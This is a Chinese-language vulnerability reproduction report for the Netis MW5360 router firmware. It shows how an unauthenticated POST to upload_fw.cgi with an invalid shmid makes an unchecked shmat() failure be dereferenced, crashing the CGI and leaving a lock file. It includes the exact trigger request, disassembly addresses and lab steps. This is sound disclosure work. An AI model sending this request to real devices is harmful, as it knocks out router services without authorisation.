# VULN-mw5360-60-segv-uploadfw-shmid —— Netis MW5360 V1.0.1.7563 upload_fw.cgi 非法 shmid 使 shmat() 返回 -1 被当作有效指针解引用崩溃（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE），`IGD_CGI_FUN_MAP`（0x43a8c0）第 4 项
  `{"upload_fw.cgi", 0x41a940, flags=3}` → handler `upload_fw`（0x41a940）；flags=3 命中
  `(flags & 2)` 的免登录分支，`IGD_GetCgiHandler` 在登录判定之前直接放行。
- 类型：**CWE-252 未检查返回值 + CWE-476 空指针/无效指针解引用**——handler 从表单取 `shmid`
  并 `atoi()`（0x41a994 / 0x41a9e0 → `$fp+0x4c`），把结果交给 `shmat(shmid, 0, 0)`
  （0x41abd0）。随后只判断返回值 `!= 0`（0x41abec `lw $t8,0x3c($fp); bnez $t8,0x41ac50`），
  **没有排除 `shmat()` 失败返回的 `(void *)-1`**，于是把 -1 当成合法基址继续做
  `ptr = (char*)shmat_ret + *(u32*)($fp+0xd4)`（0x41ac70..0x41ac84），最后
  `memcmp(ptr, "cr6c", 4)`（0x41acb8）解引用 → SIGSEGV。
- 触发：未认证 `POST /cgi-bin/upload_fw.cgi`，`Content-Type: application/x-www-form-urlencoded`，
  body `shmid=999999&size=1`（不存在的共享内存段号）。
- 可观察现象（对照 → 触发）：
  - 基线：`/var/log/boa.log` 的 `segv_handler` 行数 = 0；`skk_get.cgi?...app=routerState`
    返回 `"login_flag":"0"`（全程不带 Cookie）
  - 对照：`POST upload_fw.cgi shmid=0&size=1`（存在的段号，shmat 成功）→ HTTP 200，
    body `["131"]["131"]`，boa.log 不新增 segv 行（对照说明不是 `upload_fw.cgi` 或者
    `size=1` 本身导致崩溃）
  - 触发：`POST upload_fw.cgi shmid=999999&size=1` → HTTP 200 **空 body**（CGI 子进程在
    输出响应前已死），`/var/log/boa.log` 新增一行
    `./upload_fw.cgi(segv_handler+0x40)[0x4071d0]`（segv 行 0 → 1）；
    `GET /login.html` 仍 200（boa 主进程存活）
  - 事后效应：CGI 崩溃在 `/var/tmp/lock_all.lock` 留锁；之后未带锁的 CGI 请求（例如
    再 POST `upload_fw.cgi shmid=0&size=1`）返回 `["LOCK"]`，直到 main 的
    `GetCallTimes >= 3` 分支把锁 `rm -rf` 掉为止（重复触发可反复重新加锁）。
- 证据（本目录）：
  - `evidence/VULN-mw5360-60-segv-uploadfw-shmid.pcap` —— 68 帧真实抓包，sha256
    `763055d84733162c3b66fbafebfd09ca640efc46f68d20d097d77b29690db29f`，
    本次运行 nonce `RV-5e3e2ff23a0a66a8e0f9b967`（PCAP 原始字节出现 4 次 =
    4 个请求各带一次 `X-Repro-Nonce` 头：帧 5 / 33 / 49 / 61；repro-verify 已校验）
  - `poc/vuln-mw5360-60-segv-uploadfw-shmid.py` —— 独立可跑，末行 `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证、单个请求稳定 SIGSEGV 打死 CGI 子进程，并令后续 CGI 在锁失效前
返回 LOCK）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（只计 A:H；未证明内存破坏可控，不声称 RCE，见 §7。）

## 2. 前置条件与边界

- 不需要任何会话 Cookie：PoC 全程未带 `Cookie`，触发前用 `skk_get.cgi` 的 `routerState`
  确认 `login_flag=0`。`upload_fw.cgi` 在分发表里 flags=3（`flags & 2` 免登录位）。
- 不需要非默认配置、不需要先做 multipart 上传：直接用
  `application/x-www-form-urlencoded` 的 `shmid` / `size` 两个字段就能进入该 handler
  （0x41a994 `get_form_value(params,"shmid")`、0x41aa04 `get_form_value(params,"size")`，
  两个都在就跳过 sub_41a368 的 `/tmp/sharedata` 默认值读取）。
- 哪一层被卡住（静态 + 动态对应）：
  - 0x41ab88..0x41ab9c `access("/tmp/uuid", 0)`：出厂容器里该文件不存在 → 走下面校验路径；
  - 0x41abd0 `shmat(shmid, 0, 0)` → `$fp+0x3c`。对不存在的 shmid，`shmat` 返回 -1；
  - 0x41abec 只做 `bnez`（非零即放行），-1 被当作有效指针；
  - 0x41ac50 `ReadDataFromFile("/tmp/realsize", 0, $fp+0xd4, 8)`：出厂容器没有
    `/tmp/realsize`（只有 boa 处理 multipart 上传时才写这个 8 字节文件），所以
    `$fp+0xec` 处的 offset 保持未初始化栈值；无论偏移为多少，`ptr = 0xffffffff + offset`
    都不是合法用户态地址；
  - 0x41aca8..0x41acb8 `memcmp(ptr, "cr6c", 4)` 读该地址 → SIGSEGV（对
    `"COMPCS"` 0x41acc0 / `"COMPDS"` 0x41acf8 / `"boot"` 0x41ace0 的比较在崩溃点之后）；
  - 二进制自带的 `segv_handler`（0x4071d0）把
    `./upload_fw.cgi(segv_handler+0x40)[0x4071d0]` 写进 `/var/log/boa.log`，CGI 子进程退出，
    boa 继续服务。
- 与已交付条目的关系：
  - `VULN-mw5360-16-unauth-fw-flash-write` / `CVE-2026-73673` 用的是同一个 handler 的
    `"boot"` 魔数分支（WriteBootToFlash 写 `/dev/mtdblock0`）；
  - `VULN-mw5360-17-unauth-boa-upload-overflow-dos` 是超大 multipart 上传导致 boa 自身死亡；
  - 本条是**新机制**：`shmid` 参数不做存在性校验 → `shmat()` 的 -1 返回值被当作有效指针
    → 解引用崩溃（VULN-16 报告 §7 曾把 "shmid 参数可指向任意共享内存段等" 列为未单独定级）。
- 未验证：真实设备（`/tmp/uuid`、`/tmp/realsize` 的有无随设备运行态变化，但静态上
  即使 `/tmp/realsize` 存在，`shmat=-1` 加任意 offset 仍是非法指针，故仍会崩溃）；
  RCE / 内存破坏可控性；其它要过该 handler 的默认值路径
  （缺 `shmid` 时 sub_41a368 会读 `/tmp/sharedata`）。

## 3. 复现环境

- 镜像：`docker images` 自发现，tag `:1.0.1.7563`（脱敏，不写命名空间前缀）；
  镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：Netis MW5360 V1.0.1.7563，sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`；
  `/bin/netis.cgi` 为保留 argv[0] 的 host wrapper，实际执行未改动的厂商
  `/bin/netis.cgi.mips`（MIPS32-LE，qemu-mipsel-static 11.1.2）；boa 为厂商二进制。
- 容器：`docker run -itdP --name mw5360_w7b4g <镜像>`（仅发布 80/tcp，无特权、无 host 网络）。
- 观测方式：容器只发布 80 端口，boa.log / `/var/tmp` 的读取通过 `docker exec <容器>
  /hostbin/busybox sh -c ...`（PoC 里按端口反查容器名）。这是 lab 观测手段，不是漏洞利用的一部分。

## 4. 复现步骤（可重跑）

```bash
# 0) macOS 垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563

# 1) 全新容器（基线要求 boa.log 无 segv 行）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_w7b4g "$IMG"
PORT=$(docker port mw5360_w7b4g 80/tcp | sed 's/.*://')
# 等 /login.html 200

# 2) 手动跑 PoC
python3 poc/vuln-mw5360-60-segv-uploadfw-shmid.py --target http://127.0.0.1:$PORT

# 3) 抓包 + 严格验证
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-60-segv-uploadfw-shmid.py \
     --target http://127.0.0.1:$PORT --cve VULN-mw5360-60-segv-uploadfw-shmid \
     --iface lo0 --capture-port $PORT --max-secs 30 --json
# → REPRO_VERIFY: PASS，pcap 68 帧，nonce RV-5e3e2ff23a0a66a8e0f9b967
```

## 5. 判定依据（证据）

### 5.1 PCAP

- `evidence/VULN-mw5360-60-segv-uploadfw-shmid.pcap`：68 帧，sha256
  `763055d84733162c3b66fbafebfd09ca640efc46f68d20d097d77b29690db29f`；
  nonce `RV-5e3e2ff23a0a66a8e0f9b967` 在 PCAP 原始字节中出现 4 次（带 `X-Repro-Nonce` 头的
  4 个 HTTP 请求：帧 5 GET routerState、帧 33 POST 对照、帧 49 POST 触发、帧 61 GET login.html）
- tshark 摘要（`tshark -r <pcap> -n -Y http`）：
  - 帧 5  `GET /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState` → 帧 23 200
  - 帧 33 `POST /cgi-bin/upload_fw.cgi`（14 字节 body：`shmid=0&size=1`）
    → 帧 39 200，body 十六进制 `5b22313331225d5b22313331225d` = `["131"]["131"]`
  - 帧 49 `POST /cgi-bin/upload_fw.cgi`（19 字节 body：`shmid=999999&size=1`）
    → 帧 53 `HTTP/1.1 200 OK`，body 长度 0（空）
  - 帧 61 `GET /login.html` → 帧 63 200（body 5107 字节，页面正常）

### 5.2 关键响应 / 日志

- 触发后容器内 `/var/log/boa.log` 末行（抓包容器 `mw5360_w7b4g`，与 pcap 同一次运行）：

  ```
   21:49:35 shmid = 999999 size= 1
  /bin/sh: can't create /proc/sys/vm/drop_caches: Read-only file system
  /bin/sh: can't create /proc/sys/vm/drop_caches: Read-only file system
  ./upload_fw.cgi(segv_handler+0x40)[0x4071d0]
  ```

  （同一 log 中对照组 `shmid=0&size=1` 之后是
  `[(upload_fw.c)upload_fw-(481)] 21:49:35 config: ptr , cr6c COMPCS`、
  `21:49:35 stop upload`，无 segv 行。触发组的前两行是 handler 在崩溃点之前
  `system("echo 1 > /proc/sys/vm/drop_caches")` / `system("echo 2 > /proc/sys/vm/drop_caches")`
  的正常输出；容器 sysfs 只读所以报错，不影响后续路径。最后一行是 segv_handler 的固定格式。）
- 触发后 `ls /var/tmp` 出现 `lock_all.lock`（0 字节）；此时再 `POST upload_fw.cgi
  shmid=0&size=1` 得到 `["LOCK"]`（main 0x4074c8 `open("/tmp/lock_all.lock", 0x702, 0644)`
  失败 → 计数 <3 时 printf `["LOCK"]` 返回；到 3 次才 `system("rm -rf /tmp/lock_all.lock")`）。
  之后这两个副作用由 PoC 的 finally 不清理（lab 容器用完即 `docker rm -f`）。

### 5.3 静态依据（netis.cgi.mips）

- `IGD_CGI_FUN_MAP` 0x43a8c0，第 4 项（0x43a8f0）：`upload_fw.cgi`, handler `0x41a940`, flags `3`
- `upload_fw`（0x41a940）：
  - 0x41a98c..0x41a9ec `get_form_value(params, "shmid")` @0x41a994 → `atoi` @0x41a9e0 → `$fp+0x4c`
  - 0x41a9f0..0x41aa54 `get_form_value(params, "size")` @0x41aa04 → `atoi` @0x41aa48 → `$fp+0x50`
  - 0x41aa58..0x41aa74 参数缺失才调用 `sub_41a368`（读 `/tmp/sharedata`, fopen/fscanf "%d %d"）
  - 0x41aab4 `isUpgrade("upload_fw")` @0x42a380（libapmib 导出，0x110f4）非 0 → 0x41ab58
  - 0x41ab88..0x41ab9c `access("/tmp/uuid", 0)`（字符串 0x42871c）
  - 0x41abd0 `shmat(shmid, 0, 0)` → `$fp+0x3c`
  - 0x41abec `lw $t8,0x3c($fp)`; 0x41abf0 `bnez $t8,0x41ac50`（**只挡 NULL，不挡 -1**）
  - 0x41ac50..0x41ac68 `ReadDataFromFile("/tmp/realsize", 0, $fp+0xd4, 8)`（字符串 0x428774）
  - 0x41ac70..0x41ac84 `ptr = *(ptr at $fp+0x3c) + *(u32*)($fp+0xd4)`；`size = *(u32*)($fp+0xd8)`
  - 0x41ac98/0x41aca8 `memcmp(ptr, "cr6c" @0x4287cc, 4)` 及随后 `"COMPCS"`@0x4287d4、
    `"COMPDS"`@0x4287dc、`"boot"`@0x4287e4 的比较 → 读非法地址 → SIGSEGV
  - `segv_handler` 0x4071d0 行格式：`./upload_fw.cgi(segv_handler+0x40)[0x4071d0]`
  - 锁：`/tmp/lock_all.lock`（0x425728）、`rm -rf /tmp/lock_all.lock`（0x42573c）、
    `["LOCK"]`（0x425758）在 main 0x4074c8 起的路径
- 证据产物：pcap 68 帧 / sha256 763055d8… / nonce RV-5e3e2ff23a0a66a8e0f9b967。

### 5.4 MANIFEST 登记

`repro-verify.sh ... --nonce RV-5e3e2ff23a0a66a8e0f9b967 --update-manifest` 以同一 nonce
在全新容器复跑通过并原子写入 MANIFEST（含 verdict PASS、pcap/nonce/sha256/68 帧）。

## 6. 对照表

| 请求（均未带 Cookie） | HTTP | body | boa.log segv 行 | 说明 |
|---|---|---|---|---|
| GET skk_get routerState | 200 | `{"login_flag":"0",...}` | 0 | 未认证上下文 |
| POST upload_fw `shmid=0&size=1` | 200 | `["131"]["131"]` | 0 | 存在的段号：shmat 成功 → 魔数比较失败 → "stop upload"（不崩溃） |
| POST upload_fw `shmid=999999&size=1` | 200 | （空） | 1（`./upload_fw.cgi(segv_handler+0x40)[0x4071d0]`） | shmat 返回 -1 被当指针 → memcmp 解引用崩溃 |
| GET /login.html | 200 | 正常页面 5107 字节 | 1 | boa 存活 |

## 7. 没测的部分

- 真实 MW5360 设备上 `/tmp/uuid` / `/tmp/realsize` 的实际运行态未测；lab 镜像里两者默认都不存在。
  静态上 `/tmp/realsize` 存在时也只会把 offset 读进 `$fp+0xd4`，`ptr = (void*)-1 + offset`
  仍不是合法地址，因此预期仍崩溃，但未在 lab 里构造 multipart 场景复测。
- 只验证了到 SIGSEGV 为止；未证明该崩溃可变成可控写 / RCE（`memcmp` 是只读解引用）。
- 未对 `upload_config.cgi`（同 handler，flags=1）单独跑 PoC；静态上它走同一个 `upload_fw` 函数。
- 未对“缺 `shmid` 参数 → sub_41a368 读 `/tmp/sharedata`”这一分支做完整测试（该文件在 lab
  不存在，`fscanf` 失败后行为未逐条验证）。
- 未评估对 `shm` 段删除（`shmctl(shmid, IPC_RMID)`）的后续影响；在 lab 里删除 `shmid=0`
  后 aPmib 会按同一 key 重建段，配置（改过的口令）仍保留，未见配置重置，未单独定级。

## 8. 参考

- 同 CGI 的既有条目：`VULN-mw5360-16-unauth-fw-flash-write`、
  `VULN-mw5360-17-unauth-boa-upload-overflow-dos`、`CVE-2026-73673`
- vendor 参考：boa 0.94.14rc21（`Server: Boa/0.94.14rc21`）
- 静态工具：`_build/agents/main_lead/dis2.py`、`_build/agents/wave7b/annot_netis.py`、
  `_build/agents/wave7b2/refs2.py`
